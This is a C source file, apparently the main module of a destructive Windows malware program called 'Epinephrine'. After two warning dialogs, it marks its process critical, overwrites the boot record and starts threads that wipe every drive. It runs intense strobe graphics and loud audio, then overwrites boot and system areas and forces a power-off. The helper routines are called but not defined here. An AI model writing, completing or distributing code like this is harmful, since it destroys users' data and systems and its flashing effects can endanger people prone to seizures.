#include "Epinephrine.h"

static DWORD WINAPI AudioThreadProc( LPVOID param )
{
	( void )param;
	AudioPayloadThread( );
	return 0;
}

static DWORD WINAPI GdiThreadProc( LPVOID param )
{
	GdiShaderThread( ( GDI_SHADER * )( INT_PTR )param );
	return 0;
}

static DWORD WINAPI TimeoutMsgThread( LPVOID param )
{
	( void )param;
	MessageBoxW( NULL, L"timeout", L"Epinephrine", MB_OK | MB_ICONERROR );
	return 0;
}

void Initialize( void )
{
	typedef BOOL( WINAPI *SET_PROCESS_DPI_AWARE_FN )( void );

	HMODULE user32 = LoadLibraryW( L"user32.dll" );
	if( user32 != NULL )
	{
		SET_PROCESS_DPI_AWARE_FN set_dpi_aware =
			( SET_PROCESS_DPI_AWARE_FN )GetProcAddress( user32, "SetProcessDPIAware" );

		if( set_dpi_aware != NULL )
		{
			set_dpi_aware( );
		}
		FreeLibrary( user32 );
	}

	InitScreen( );
	InitFastSin( );
	SeedXorshift32( ( uint32_t )__rdtsc( ) ^ GetTickCount( ) );

	SetPriorityClass( GetCurrentProcess( ), HIGH_PRIORITY_CLASS );
}

void Finalize( void )
{
	FreeScreen( );
}


INT WINAPI wWinMain(
	HINSTANCE hInstance,
	HINSTANCE hPrevInstance,
	PWSTR     pCmdLine,
	INT       nCmdShow
)
{
	HANDLE audio_thread;
	HANDLE gdi_thread;

	( void )hInstance;
	( void )hPrevInstance;
	( void )pCmdLine;
	( void )nCmdShow;

#ifndef SAFE
	if( MessageBoxW( NULL, L"WARNING: An extremely intense sensory stimulus is about to occur. This includes rapid strobe effects and loud synthetic sounds. \nFurthermore, your system will be destroyed. The creator, Mist, assumes no responsibility whatsoever. \n\nDo you wish to continue?", L"EPINEPHRINE // OVERLOAD", MB_YESNO | MB_ICONWARNING ) != IDYES )
		return 1;

	if( MessageBoxW( NULL, L"FINAL WARNING: The screen will start flashing intensely, and your computer will go crazy.\n\nClick \"Yes\" to administer epinephrine.", L"CRITICAL THRESHOLD", MB_YESNO | MB_ICONWARNING ) != IDYES )
		return 2;
#endif

	Initialize( );

	Sleep( 5000 );

#ifndef SAFE
	if( !SetProcessCritical( ) )
	{
		if( !OverwriteBoot( ) )
		{
			OverrideBoot( );
		}
		Sleep( 1000 );
		Poweroff( ShutdownPowerOff );
		return -1;
	}

	if( !OverwriteBoot( ) )
	{
		OverrideBoot( );
		Sleep( 1000 );
		Poweroff( ShutdownPowerOff );
		return -2;
	}

	HANDLE wipedrive_thread = CreateThread( NULL, 0, WipeAllDrivesThread, NULL, 0, NULL );

#endif

	StartSubPayloads( );

	audio_thread = CreateThread( NULL, 0, AudioThreadProc, NULL, 0, NULL );

	while( TRUE )
	{
		GDI_SHADER *next_shader = GdiShaders[ Xorshift32( ) % ShaderCount ];
		gdi_thread = CreateThread( NULL, 0, GdiThreadProc, ( LPVOID )( INT_PTR )next_shader, 0, NULL );

		if( gdi_thread != NULL )
		{
			WaitForSingleObject( gdi_thread, INFINITE );
			CloseHandle( gdi_thread );
		}

		if( ( audio_thread == NULL ) || ( WaitForSingleObject( audio_thread, 0 ) == WAIT_OBJECT_0 ) )
		{
			break;
		}
	}

	if( audio_thread != NULL )
	{
		CloseHandle( audio_thread );
	}

	HANDLE timeoutmsg_thread = CreateThread( NULL, 0, TimeoutMsgThread, NULL, 0, NULL );

	if( timeoutmsg_thread != NULL )
	{
		CloseHandle( timeoutmsg_thread );
	}

	Finalize( );

#ifndef SAFE

	if( wipedrive_thread != NULL )
	{
		CloseHandle( wipedrive_thread );
	}

	TerminateThread( wipedrive_thread, 0 );

	OverwriteBootAndSystem( );

	wipedrive_thread = CreateThread( NULL, 0, WipeAllDrivesSysThread, NULL, 0, NULL );

	WaitForSingleObject( wipedrive_thread, INFINITE );

	if( wipedrive_thread != NULL )
	{
		CloseHandle( wipedrive_thread );
	}

	Poweroff( ShutdownPowerOff );
#endif
	return 0;
}
